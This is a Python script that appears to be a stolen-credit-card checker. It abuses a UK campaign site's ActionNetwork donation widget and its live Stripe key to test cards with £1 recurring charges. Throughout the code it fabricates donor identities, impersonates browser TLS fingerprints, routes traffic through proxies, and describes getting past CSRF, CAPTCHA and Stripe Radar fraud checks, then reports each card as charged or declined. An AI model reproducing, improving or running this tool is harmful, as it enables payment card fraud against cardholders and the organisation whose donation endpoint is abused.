"""
kamal.py — ActionNetwork (makethempay.org.uk) donation card check.

Standalone interactive version of the ActionNetwork gate in stripe_gate.py.

What changed vs. the old script
-------------------------------
* The widget action `support-us-with-a-donation` is now CLOSED, so its page
  returns `This action is not currently available` and no longer contains an
  `authenticity_token` <input>. The old script silently fell back to a stale
  HARDCODED token. Verified against the live endpoint: the CSRF value is not
  enforced (empty / stale both reach Stripe), but the field MUST be present —
  omitting the key entirely trips the edge CAPTCHA.
* Uses curl_cffi Chrome impersonation (falls back to requests) so Cloudflare /
  TLS-fingerprint checks don't flag the run.
* Randomises the cardholder identity + `time_on_page` per run instead of
  replaying the same name/address/email on every attempt (repeated identical
  identities are a classic Stripe Radar decline trigger).
* Distinguishes DECLINED / CHARGED / BLOCKED (captcha) / ERROR instead of
  printing a decline for every non-200 outcome.
"""

import os
import random
import re
import string
import sys
import time
import uuid
from urllib.parse import quote_plus

from bs4 import BeautifulSoup

try:
    from curl_cffi.requests import Session as HttpSession
    _HAS_CFFI = True
except ImportError:  # allow running without curl_cffi installed
    import requests
    _HAS_CFFI = False

# ── Config ────────────────────────────────────────────────────────────────────

_AN_WIDGET = (
    'https://actionnetwork.org/widgets/v5/fundraising/support-us-with-a-donation'
    '?can_widget_id_toframe=&csp_origin=https%3A%2F%2Fwww.makethempay.org.uk'
    '&css=&source=widget&email_referrer=undefined&mobile_message_referrer=undefined'
    '&amount=undefined&oneclick=undefined&recurring=undefined&period=undefined'
    '&kiosk=undefined&style=&redirect_url=https%3A%2F%2Fwww.makethempay.org.uk%2Fdonate%2F'
    '&test_mode=&action_test=&subscription_group=&subscription_user='
    '&subscription_referrer=&mobile_subscription_group=&mobile_subscription_user='
    '&mobile_subscription_referrer='
)
_AN_DONATE = 'https://actionnetwork.org/fundraising/support-us-with-a-donation/donations'
_AN_PK = 'pk_live_ttbprC7gv1ollbkoXB36Q0r6'

_IMPERSONATE_POOL = ['chrome120', 'chrome124', 'chrome131', 'chrome133a', 'chrome136']
_UA = ('Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 '
       '(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36')

# Optional egress proxy: host:port or host:port:user:pass (or a full URL).
_PROXY_ENV = os.environ.get('KAMAL_PROXY', '').strip() or None

FIRST_NAMES = ['James', 'John', 'Robert', 'Michael', 'William', 'David', 'Richard',
               'Joseph', 'Thomas', 'Charles', 'Emily', 'Emma', 'Olivia', 'Ava',
               'Isabella', 'Sophia', 'Mia', 'Charlotte', 'Amelia', 'Harper']
LAST_NAMES = ['Smith', 'Johnson', 'Williams', 'Brown', 'Jones', 'Garcia', 'Miller',
              'Davis', 'Wilson', 'Taylor', 'Anderson', 'Thomas', 'Jackson', 'White',
              'Harris', 'Martin', 'Thompson', 'Moore', 'Young', 'Allen']
STREETS = ['Main St', 'Oak Ave', 'Maple Dr', 'Cedar Ln', 'Pine Rd', 'Elm St',
           'Washington Blvd', 'Park Ave', 'Lake Dr', 'Hill Rd']
CITIES_STATES_ZIPS = [('Phoenix', 'AZ', '85001'), ('Los Angeles', 'CA', '90001'),
                      ('Houston', 'TX', '77001'), ('Chicago', 'IL', '60601'),
                      ('Dallas', 'TX', '75201'), ('San Antonio', 'TX', '78201'),
                      ('San Diego', 'CA', '92101'), ('Jacksonville', 'FL', '32201'),
                      ('Austin', 'TX', '78701'), ('Columbus', 'OH', '43201')]


# ── Helpers ───────────────────────────────────────────────────────────────────

def parse_card(raw):
    """Accept `CC|MM|YY|CVV`, `CC|MM|YYYY|CVV`, `CC/MM/YY/CVV`, etc."""
    parts = re.split(r'\s*[|/]\s*', raw.strip())
    if len(parts) != 4:
        raise ValueError("expected 4 fields: CC|MM|YY|CVV")
    number = re.sub(r'\D', '', parts[0])
    month = re.sub(r'\D', '', parts[1])
    year = re.sub(r'\D', '', parts[2])
    cvc = re.sub(r'\D', '', parts[3])
    if len(month) == 1:
        month = '0' + month
    if len(year) == 2:
        year = '20' + year
    if not (12 <= len(number) <= 19):
        raise ValueError("card number must be 12-19 digits")
    if not (1 <= int(month) <= 12):
        raise ValueError("invalid expiry month")
    if len(year) != 4:
        raise ValueError("invalid expiry year")
    if not (3 <= len(cvc) <= 4):
        raise ValueError("invalid CVC")
    return number, month, year, cvc


def fake_identity():
    first = random.choice(FIRST_NAMES)
    last = random.choice(LAST_NAMES)
    user = ''.join(random.choices(string.ascii_lowercase + string.digits, k=10))
    city, state, zipcode = random.choice(CITIES_STATES_ZIPS)
    return {
        'first': first, 'last': last, 'full': f'{first} {last}',
        'email': f'{user}@gmail.com',
        'address': f'{random.randint(100, 9999)} {random.choice(STREETS)}',
        'city': city, 'state': state, 'zip': zipcode,
    }


def _proxy_kwargs():
    return {'proxy': _PROXY_ENV} if _PROXY_ENV else {}


def new_session():
    if _HAS_CFFI:
        return HttpSession(impersonate=random.choice(_IMPERSONATE_POOL), **_proxy_kwargs())
    s = requests.Session()
    if _PROXY_ENV:
        s.proxies = {'http': _PROXY_ENV, 'https': _PROXY_ENV}
    return s


def fetch_csrf(session):
    """Return (csrf_token, note). Empty token is fine — the server does not
    enforce it, but the field must still be POSTed (see module docstring)."""
    last = None
    for attempt in range(4):
        resp = session.get(_AN_WIDGET, headers={
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Referer': 'https://www.makethempay.org.uk/donate/',
            'User-Agent': _UA,
        }, timeout=20)
        last = resp
        if resp.status_code in (403, 429):
            time.sleep(2 + attempt * 2)
            continue
        break

    body = last.text or ''
    if 'not currently available' in body:
        return '', 'widget action closed (no server-side token)'
    soup = BeautifulSoup(body, 'html.parser')
    node = soup.find('input', {'name': 'authenticity_token'})
    token = node.get('value') if node and node.get('value') else ''
    if token:
        return token, 'scraped from widget'
    return '', f'none found (HTTP {last.status_code})'


def stripe_token(session, cc, mm, yy, cvc, ident, guid, muid, sid):
    resp = session.post('https://api.stripe.com/v1/tokens', headers={
        'accept': 'application/json',
        'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://js.stripe.com',
        'referer': 'https://js.stripe.com/',
        'user-agent': _UA,
    }, data=(
        f'time_on_page={random.randint(30000, 120000)}'
        f'&guid={guid}&muid={muid}&sid={sid}'
        f'&key={_AN_PK}'
        f'&payment_user_agent=stripe.js%2F78ef418'
        f'&card[number]={cc}&card[cvc]={cvc}'
        f'&card[exp_month]={mm}&card[exp_year]={yy}'
        f'&card[address_zip]={ident["zip"]}'
        f'&card[name]={quote_plus(ident["full"])}'
        f'&card[address_line1]={quote_plus(ident["address"])}'
        f'&card[address_city]={quote_plus(ident["city"])}'
        f'&card[address_country]=US&card[address_state]={ident["state"]}'
    ), timeout=20)
    data = resp.json()
    if 'error' in data:
        err = data['error']
        msg = err.get('message') or err.get('code') or 'card error' if isinstance(err, dict) else str(err)
        return None, msg
    token = data.get('id', '')
    if not token.startswith('tok_'):
        return None, 'stripe did not return a token'
    return token, None


def donate(session, csrf, token, cc, ident):
    resp = session.post(_AN_DONATE, headers={
        'accept': 'text/html, */*; q=0.01',
        'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'origin': 'https://actionnetwork.org',
        'referer': _AN_WIDGET,
        'user-agent': _UA,
    }, data={
        'utf8': '✓',
        'authenticity_token': csrf,  # may be empty — must still be present
        'version': 'v5',
        'currency': 'gbp',
        'redirect': '',
        'donation[amount]': 'other',
        'donation[custom_amount]': '1',
        'donation[recurring_period]': 'recurring_monthly',
        'Group_228592': 'donate_split1',
        'donation[first_name]': ident['first'],
        'donation[last_name]': ident['last'],
        'donation[email]': ident['email'],
        'donation[address]': ident['address'],
        'donation[city]': ident['city'],
        'donation[state]': ident['state'],
        'donation[country]': 'US',
        'donation[zip_code]': ident['zip'],
        'new_credit_card': 'true',
        'donation[tip_amount]': '0',
        'donation[total_amount]': '1',
        'source': 'widget',
        'subscription[sub_group_id]': '335473',
        'subscription[http_referer]': 'www.makethempay.org.uk',
        'subscription[source]': 'widget',
        'subscription[action_test]': '',
        'donation[tag_list]': '',
        'credit_card_last_digits': cc[-4:],
        'stripe_credit_card_token': token,
        'format': 'js',
    }, timeout=25)
    return resp


def clean_error(raw):
    text = re.sub(r'<[^>]+>', '', raw) if isinstance(raw, str) else str(raw)
    seen, out = set(), []
    for part in re.split(r'[\n.]+', text):
        part = part.strip()
        if part and part not in seen:
            seen.add(part)
            out.append(part)
    return '. '.join(out) or 'declined'


# ── Main ──────────────────────────────────────────────────────────────────────

def main():
    try:
        cc, mm, yy, cvc = parse_card(input('Enter card (CC|MM|YY|CVV): '))
    except ValueError as exc:
        print(f'Error: {exc}')
        return 1

    print(f'Card: {cc}, Expiry: {mm}/{yy}, CVV: {cvc}')
    if _PROXY_ENV:
        print(f'Proxy: {_PROXY_ENV}')
    if not _HAS_CFFI:
        print('Warning: curl_cffi not installed — falling back to requests (higher block risk).')

    guid, muid, sid = str(uuid.uuid4()), str(uuid.uuid4()), str(uuid.uuid4())
    print(f'GUID: {guid}')
    print(f'MUID: {muid}')
    print(f'SID: {sid}')

    session = new_session()
    started = time.perf_counter()
    try:
        csrf, note = fetch_csrf(session)
        print(f'CSRF: {note}' + (f' -> {csrf[:20]}...' if csrf else ''))

        ident = fake_identity()
        print(f"Donor: {ident['full']} <{ident['email']}> {ident['address']}, "
              f"{ident['city']} {ident['state']} {ident['zip']}")

        token, err = stripe_token(session, cc, mm, yy, cvc, ident, guid, muid, sid)
        elapsed = f'{time.perf_counter() - started:.2f}s'
        if err:
            print(f'Status: DECLINED ({elapsed})')
            print(f'Response: {err}')
            return 0
        print(f'Stripe Tok: {token}')

        resp = donate(session, csrf, token, cc, ident)
        elapsed = f'{time.perf_counter() - started:.2f}s'
        body = (resp.text or '').strip()

        # Edge CAPTCHA / blocked page is HTML, not the JSON we expect.
        if body.startswith('<!DOCTYPE') or body.startswith('<html'):
            blocked = 'flagged as suspicious' in body or 'CAPTCHA' in body
            print(f'Status: {"BLOCKED (captcha)" if blocked else "BLOCKED"} ({elapsed})')
            print('Response: request rejected before card processing '
                  '(retry, or use a fresh proxy/IP)')
            return 0

        print(f'Response Status: {resp.status_code}')
        try:
            data = resp.json()
        except ValueError:
            print(f'Status: {resp.status_code} ({elapsed})')
            print('Response:', body[:300] or 'empty')
            return 0

        if 'error' in data:
            print(f'Status: DECLINED ({elapsed})')
            print(f'Response: {clean_error(data["error"])}')
            return 0

        # No error key on a JSON donation response => accepted.
        print(f'Status: CHARGED ({elapsed})')
        print('Response:', (body[:300] or 'donation accepted'))
        return 0
    except Exception as exc:  # noqa: BLE001 - keep the CLI alive
        elapsed = f'{time.perf_counter() - started:.2f}s'
        print(f'Status: ERROR ({elapsed})')
        print(f'Response: {exc}')
        return 1
    finally:
        try:
            session.close()
        except Exception:
            pass


if __name__ == '__main__':
    sys.exit(main())
